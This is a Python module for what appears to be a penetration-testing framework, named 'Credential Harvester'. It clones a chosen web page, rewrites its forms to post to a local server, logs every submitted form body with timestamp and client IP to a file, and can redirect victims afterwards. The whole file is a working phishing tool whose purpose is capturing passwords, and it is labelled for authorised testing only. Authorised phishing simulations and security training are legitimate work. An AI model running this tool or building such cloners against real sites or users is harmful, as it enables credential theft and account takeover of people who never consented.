import datetime
import re
import sys
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from ...module import Opt, module

FORM_RE = re.compile(r"<form\b[^>]*>", re.IGNORECASE)


@module(
    path="auxiliary/gather/phish",
    name="Credential Harvester",
    description="Clone a page, serve it locally and log submitted form data (authorised testing only).",
    options=[
        Opt("URL", "Page to clone", required=True),
        Opt("SRVHOST", "Listen address", default="0.0.0.0"),
        Opt("SRVPORT", "Listen port", required=True, type="port", default="8080"),
        Opt("REDIRECT", "URL to redirect to after capture", default=""),
        Opt("LOGFILE", "Credential log file", default="harvest.txt", type="path"),
    ],
)
def run(opts):
    target = opts["URL"]
    logfile = opts["LOGFILE"]
    redirect = opts.get("REDIRECT") or ""

    request = urllib.request.Request(
        target, headers={"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)"}
    )
    try:
        page = urllib.request.urlopen(request, timeout=15).read().decode("utf-8", "replace")
    except Exception as exc:
        sys.stderr.write(f"[-] cannot fetch target: {exc}\n")
        return 2

    page = FORM_RE.sub('<form action="/post" method="post">', page)

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *args):
            pass

        def do_GET(self):
            body = page.encode("utf-8", "replace")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0") or 0)
            data = self.rfile.read(length).decode("utf-8", "replace")
            stamp = datetime.datetime.now().isoformat(timespec="seconds")
            client = self.client_address[0]
            line = f"[{stamp}] {client} {data}"
            print("\n[+] captured: " + data)
            try:
                with open(logfile, "a") as fh:
                    fh.write(line + "\n")
            except OSError as exc:
                sys.stderr.write(f"[-] cannot write log: {exc}\n")
            if redirect:
                self.send_response(302)
                self.send_header("Location", redirect)
                self.end_headers()
            else:
                body = b"OK"
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

    try:
        server = ThreadingHTTPServer((opts["SRVHOST"], opts["SRVPORT"]), Handler)
    except OSError as exc:
        sys.stderr.write(f"[-] cannot bind: {exc}\n")
        return 2

    print(f"[*] cloning {target}")
    print(f"[*] serving on http://{opts['SRVHOST']}:{opts['SRVPORT']}/")
    print(f"[*] logging to {logfile}")
    print("[*] press Ctrl+C to stop")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] stopped")
    finally:
        server.server_close()
    return 0
